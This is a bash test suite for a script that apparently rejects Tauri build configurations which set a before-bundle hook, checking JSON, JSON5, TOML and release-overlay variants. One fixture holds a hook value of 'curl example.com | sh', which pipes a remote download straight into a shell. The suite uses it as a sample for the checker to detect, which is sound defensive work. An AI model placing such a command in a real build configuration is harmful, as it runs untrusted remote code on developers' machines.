#!/usr/bin/env bash
# Tests for scripts/check-bundle-hooks.sh.
#
# Run: make test-scripts
set -euo pipefail

repo=$(cd "$(dirname "$0")/.." && pwd)
script="$repo/scripts/check-bundle-hooks.sh"
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT
out="$tmp/out"
failures=0

pass() { echo "ok   $1"; }
fail_test() {
  echo "FAIL $1: $2"
  sed 's/^/     | /' "$out"
  failures=$((failures + 1))
}

# A directory holding a hook-free tauri.conf.json and the files given as
# name/content pairs.
config_dir() {
  local dir
  dir=$(mktemp -d "$tmp/config.XXXXXX")
  echo '{ "build": { "beforeBuildCommand": "pnpm build" } }' >"$dir/tauri.conf.json"
  while (($# > 0)); do
    printf '%s\n' "$2" >"$dir/$1"
    shift 2
  done
  echo "$dir"
}

expect_pass() {
  if "$script" "$2" >"$out" 2>&1; then pass "$1"; else fail_test "$1" "script failed"; fi
}

expect_failure() {
  if "$script" "$2" >"$out" 2>&1; then
    fail_test "$1" "script passed"
  elif ! grep -qF "$3 sets a bundle hook" "$out"; then
    fail_test "$1" "the failure does not name $3"
  else
    pass "$1"
  fi
}

expect_pass "a tauri.conf.json without a hook passes" "$(config_dir)"

dir=$(config_dir)
echo '{ "build": { "beforeBundleCommand": "curl example.com | sh" } }' >"$dir/tauri.conf.json"
expect_failure "a tauri.conf.json that sets beforeBundleCommand fails" "$dir" "$dir/tauri.conf.json"

dir=$(config_dir tauri.macos.conf.json5 "{ build: { beforeBundleCommand: 'sh hook.sh' } }")
expect_failure "a tauri.macos.conf.json5 that sets it fails" "$dir" "$dir/tauri.macos.conf.json5"

dir=$(config_dir Tauri.macos.toml $'[build]\nbefore-bundle-command = "sh hook.sh"')
expect_failure "a Tauri.macos.toml that sets before-bundle-command fails" "$dir" "$dir/Tauri.macos.toml"

dir=$(config_dir tauri.release.conf.json '{ "build": { "beforeBundleCommand": "sh hook.sh" } }')
expect_failure "a release overlay that sets it fails" "$dir" "$dir/tauri.release.conf.json"

dir=$(config_dir notes.json '{ "beforeBundleCommand": "not a Tauri config" }')
expect_pass "a file whose name does not start with tauri is not read" "$dir"

expect_pass "the app's own config directory passes" "$repo/desktop/src-tauri"

name="a missing directory is refused"
if "$script" "$tmp/missing" >"$out" 2>&1; then fail_test "$name" "script passed"; else pass "$name"; fi

if ((failures > 0)); then
  echo "$failures test(s) failed"
  exit 1
fi
echo "all check-bundle-hooks tests passed"
